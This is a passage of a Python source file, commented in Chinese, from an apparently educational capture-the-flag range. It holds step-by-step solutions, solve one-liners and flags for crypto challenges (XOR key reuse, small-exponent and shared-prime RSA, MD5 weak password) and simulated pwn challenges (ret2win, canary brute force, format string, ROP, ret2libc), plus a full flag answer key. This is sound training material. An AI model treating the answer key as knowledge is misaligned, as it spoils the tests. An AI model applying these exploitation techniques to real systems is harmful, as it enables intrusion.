            "python -c \"d={};[d.__setitem__(*[x.strip() for x in l.split('=',1)]) for l in open('twin.txt') if '=' in l];c1=bytes.fromhex(d['C1_HEX']);c2=bytes.fromhex(d['C2_HEX']);p=open('known.txt','rb').read();k=bytes(a^b for a,b in zip(c1,p))[:4];print(bytes(x^k[i%4] for i,x in enumerate(c2)).decode())\"",
        ],
        "answers": ["flag{x0r_tw1n_k3y_0k}"],
        "pitfalls": "钥匙只有 4 字节，解长明文时要循环使用；known.txt 的换行是 CRLF，按字节读不要 strip。",
    },
    "crypto_rsa_small_e": {
        "knowledge": "RSA 低加密指数：c = m^e mod n；当 e=3 且 m^3 < n 时模运算没有回绕，c 就是 m 的精确立方。",
        "steps": [
            "下载 rsa.txt，读出 n、e=3、c。",
            "验证 m 很短（flag 约 21 字节，m^3 远小于 1024 位 n），对 c 求整数立方根得 m。",
            "m 按大端转字节即 flag{rs4_sm4ll_e_0k}。",
        ],
        "commands": [
            BASE + "/challenge/crypto_rsa_small_e",
            BASE + "/lab/file/crypto_rsa_small_e/rsa.txt",
            "python -c \"import decimal;decimal.getcontext().prec=400;c=199928678441554145139034481414872155580227468709931983477000516669426106177998710043748215854106477907245341497550046223523328894482325758613093;m=int((decimal.Decimal(c)**(decimal.Decimal(1)/3)).to_integral_value());print(m.to_bytes((m.bit_length()+7)//8,'big').decode())\"",
        ],
        "answers": ["flag{rs4_sm4ll_e_0k}"],
        "pitfalls": "只有 m^e < n 才能直接开方；若 c 大于 n 则需 Hastad/共模等其他攻击。浮点 pow 精度不够，要用整数或高精度 Decimal。",
    },
    "crypto_hash_weakpass": {
        "knowledge": "MD5 是哈希不是加密；弱口令的摘要可用字典/彩虹表秒查。",
        "steps": [
            "下载 hash.txt，复制 32 位 MD5：f25a2fc72690b780b2a14e140ef6a9e0。",
            "用内置弱口令字典爆破：hash_crack.py --hash f25a2fc72690b780b2a14e140ef6a9e0 --json。",
            "命中明文 iloveyou；按题目提示把明文拼成 flag{iloveyou}（或看题解答案格式）提交。",
        ],
        "commands": [
            BASE + "/challenge/crypto_hash_weakpass",
            "python scripts/crypto/hash_crack.py --hash f25a2fc72690b780b2a14e140ef6a9e0 --json",
        ],
        "answers": ["flag{iloveyou}"],
        "pitfalls": "把爆破出的明文 iloveyou 套进 flag{...} 提交，不是提交哈希本身。",
    },
    "crypto_rsa_shared_prime": {
        "knowledge": "RSA 共享素数：两个模数 n1=p*q1、n2=p*q2 有公因子 p，gcd(n1,n2) 直接分解两者。",
        "steps": [
            "下载 rsa_shared.txt，读 n1、n2、e=65537、c（c 是用 n1 加密的）。",
            "p = gcd(n1, n2)，q = n1 // p，phi = (p-1)*(q-1)，d = pow(e, -1, phi)。",
            "m = pow(c, d, n1)，大端转字节得 flag{sh4r3d_pr1m3_gcd_0k}。",
        ],
        "commands": [
            BASE + "/challenge/crypto_rsa_shared_prime",
            BASE + "/lab/file/crypto_rsa_shared_prime/rsa_shared.txt",
            "python -c \"import re,math;t=open('rsa_shared.txt').read();d={k:int(v) for k,v in re.findall(r'(\\w+) = (\\d+)',t)};p=math.gcd(d['n1'],d['n2']);q=d['n1']//p;m=pow(d['c'],pow(d['e'],-1,(p-1)*(q-1)),d['n1']);print(m.to_bytes((m.bit_length()+7)//8,'big').decode())\"",
        ],
        "answers": ["flag{sh4r3d_pr1m3_gcd_0k}"],
        "pitfalls": "c 用哪个模数加密就用哪组 p/q 求 d；这里 c 对应 n1，别拿 n2 的 q 去算。",
    },
    # ── 第 46 轮（v1.13.0）：靶场新篇 · Pwn 5 关（纯 Python 模拟判题） ────────
    "pwn_ret2win_mock": {
        "knowledge": "栈溢出覆盖返回地址：offset = 缓冲区大小 + 保存的 rbp；把 win 地址按小端放进去即可 ret2win。",
        "steps": [
            "下载 ret2win.py，读常量 BUF=32、SAVED_RBP=8、WIN=0x401234。",
            "覆盖到返回地址需要 offset = 32 + 8 = 40 字节。",
            "运行 python ret2win.py --offset 40 --win 0x401234，打印 flag{r3t2w1n_0ffs3t_0k}。",
        ],
        "commands": [
            BASE + "/challenge/pwn_ret2win_mock",
            "python ret2win.py --offset 40 --win 0x401234",
        ],
        "answers": ["flag{r3t2w1n_0ffs3t_0k}"],
        "pitfalls": "64 位下 saved rbp 占 8 字节，别只填 32；--win 支持 0x 十六进制。",
    },
    "pwn_canary_guard": {
        "knowledge": "Canary 逐字节爆破：程序只回「前缀是否整个正确」，每位枚举 62 个字母数字即可贪心构造 8 字节金丝雀。",
        "steps": [
            "下载 canary.py，看到它导出 oracle(prefix)：prefix 长度 1..8，返回是否与金丝雀该前缀一致。",
            "import canary，从空串开始：对 string.ascii_letters + string.digits 每个字符试 oracle(p+c)，为真就追加到 p；重复 8 位。",
            "把得到的 8 位金丝雀传给 python canary.py <canary> 打印 flag{c4n4ry_byt3_by_byt3}。",
        ],
        "commands": [
            BASE + "/challenge/pwn_canary_guard",
            BASE + "/lab/file/pwn_canary_guard/canary.py",
            "python canary.py S3cr3tC4",
        ],
        "answers": ["flag{c4n4ry_byt3_by_byt3}"],
        "pitfalls": "oracle 只接受长度 1..8 的前缀；逐位贪心时先确认上一位已固定，不要把整个串一次性瞎猜。",
    },
    "pwn_fmt_whisper": {
        "knowledge": "格式化字符串偏移：printf 的 %N$p 可以读取第 N 个栈槽；找到装有 flag 的那一格就能读出来。",
        "steps": [
            "下载 fmt.py，读 STACK 是 1..12 号槽位（或直接逐个 --index 试）。",
            "对 N=1..12 运行 python fmt.py --index N，看哪一格输出 ASCII 以 flag 开头。",
            "第 7 格返回 flag{f0rm4t_str1ng_0ffs3t}，提交即可。",
        ],
        "commands": [
            BASE + "/challenge/pwn_fmt_whisper",
            "python fmt.py --index 7",
        ],
        "answers": ["flag{f0rm4t_str1ng_0ffs3t}"],
        "pitfalls": "槽位从 1 开始而不是 0；真实 64 位程序里前几个 %p 常是寄存器/栈残值，需要多试几个偏移。",
    },
    "pwn_rop_paper": {
        "knowledge": "ROP 链：pop rdi; ret 把栈上下一个字弹出到 rdi，再返回到 system，system 的参数就是 /bin/sh 地址。",
        "steps": [
            "下载 rop.py，读 GADGETS：pop_rdi=0x4011a3、binsh=0x402010、system=0x401050、ret=0x40101a。",
            "按调用约定排列：[pop_rdi, binsh, system]；若栈对齐要求可插入 ret 变成 [pop_rdi, binsh, ret, system]。",
            "运行 python rop.py --chain \"0x4011a3,0x402010,0x401050\" 打印 flag{r0p_ch41n_plann3r}。",
        ],
        "commands": [
            BASE + "/challenge/pwn_rop_paper",
            "python rop.py --chain \"0x4011a3,0x402010,0x401050\"",
        ],
        "answers": ["flag{r0p_ch41n_plann3r}"],
        "pitfalls": "pop rdi 后面必须先跟参数 binsh，再跟 system 地址；不要把顺序写成 system 在前。",
    },
    "pwn_ret2libc_leak": {
        "knowledge": "ret2libc：泄露 libc 函数真实地址减去其符号偏移得到 libc 基址，再加 system 与 /bin/sh 偏移即得目标地址。",
        "steps": [
            "下载 ret2libc.py，读 PUTS_LEAK=0x7f3b2c084420、PUTS_OFF=0x84420、SYSTEM_OFF=0x52290、BINSH_OFF=0x1b75aa。",
            "base = 0x7f3b2c084420 - 0x84420 = 0x7f3b2c000000；system = base + 0x52290 = 0x7f3b2c052290；binsh = base + 0x1b75aa = 0x7f3b2c1b75aa。",
            "运行 python ret2libc.py --system 0x7f3b2c052290 --binsh 0x7f3b2c1b75aa 打印 flag{r3t2l1bc_l34k_0k}。",
        ],
        "commands": [
            BASE + "/challenge/pwn_ret2libc_leak",
            "python ret2libc.py --system 0x7f3b2c052290 --binsh 0x7f3b2c1b75aa",
        ],
        "answers": ["flag{r3t2l1bc_l34k_0k}"],
        "pitfalls": "偏移是相对 libc 基址的，必须先减 puts 偏移再加目标偏移；libc 基址通常页对齐（低 12 位为 0）。",
    },
}

# 第 32 轮（v1.3.0）：原 33 颗 flag → 归属关卡（第 45 轮 +10、第 46 轮 +10 → 共 53 颗）（flag 提交校验用；从原 vuln_lab 迁移来避免答案字面量重复）
FLAG_OWNERS = {
    "flag{l4b_union_1s_e4sy}": "sqli_union",
    "flag{l4b_bool_bl1nd_0k}": "sqli_bool",
    "flag{l4b_t1me_bl1nd_0k}": "sqli_time",
    "flag{l4b_r3l1c_b0x_2077}": "sqli_err",
    "flag{s2_sql_boss_box}": "sqli_post",
    "flag{s2_nosql_regex_drawer}": "nosql",
    "flag{s2_xss_cookie_heist}": "xss",
    "flag{s2_cmd_cat_flag}": "cmd",
    "flag{s2_path_root_flag}": "path",
    "flag{s2_ssrf_iam_creds}": "ssrf",
    "flag{s2_ssti_global_flag}": "ssti",
    "flag{s2_crlf_boss_header}": "crlf",
    "flag{s2_xxe_root_flag}": "xxe",
    "flag{robots_txt_is_easy}": "robots",
    "flag{look_at_headers}": "headers",
    "flag{html_comment_hidden}": "comment",
    "flag{source_leak}": "source",
    "flag{backup_file_leak}": "backup",
    "flag{js_file_leak}": "js",
    "flag{api_json_debug}": "api",
    "flag{cookie_admin_1}": "cookie",
    "flag{idor_uid_0}": "idor",
    "flag{case_bypass_waf}": "waf",
    "flag{header_spoof_local}": "params",
    "flag{user_agent_check}": "ua",
    "flag{try_post_method}": "method",
    "flag{follow_redirect}": "redirect",
    "flag{base64_is_easy}": "base64",
    "flag{rot13_is_easy}": "rot13",
    "flag{url_encode_is_easy}": "urlencode",
    "flag{hex_encode_is_easy}": "hex",
    "flag{md5_is_password}": "md5",
    "flag{weak_password_admin}": "weakpass",
    # 第 45 轮（v1.11.0）：靶场新篇试点 10 颗 flag
    "flag{x0r_g4t3_ok}": "rev_xor_gate",
    "flag{pyc_wh1sp3r_ok}": "rev_pyc_whisper",
    "flag{rc4_n0teb00k}": "rev_rc4_notebook",
    "flag{m4z3_p4th_0k}": "rev_maze_key",
    "flag{l4y3r_by_l4y3r}": "rev_base64_loop",
    "flag{png_t4il_s3cr3t}": "misc_png_tail",
    "flag{zero_w1dth_0k}": "misc_zero_width",
    "flag{brainfuck_0k}": "misc_brainfuck",
    "flag{morse0k}": "misc_morse_audio",
    "flag{zip_c0mm3nt_0k}": "misc_zip_note",
    # 第 46 轮（v1.13.0）：Crypto 5 + Pwn 5 颗 flag
    "flag{c43s4r_t34_t1m3}": "crypto_caesar_tea",
    "flag{x0r_tw1n_k3y_0k}": "crypto_xor_twin",
    "flag{rs4_sm4ll_e_0k}": "crypto_rsa_small_e",
    "flag{iloveyou}": "crypto_hash_weakpass",
    "flag{sh4r3d_pr1m3_gcd_0k}": "crypto_rsa_shared_prime",
    "flag{r3t2w1n_0ffs3t_0k}": "pwn_ret2win_mock",
    "flag{c4n4ry_byt3_by_byt3}": "pwn_canary_guard",
    "flag{f0rm4t_str1ng_0ffs3t}": "pwn_fmt_whisper",
    "flag{r0p_ch41n_plann3r}": "pwn_rop_paper",
    "flag{r3t2l1bc_l34k_0k}": "pwn_ret2libc_leak",
}
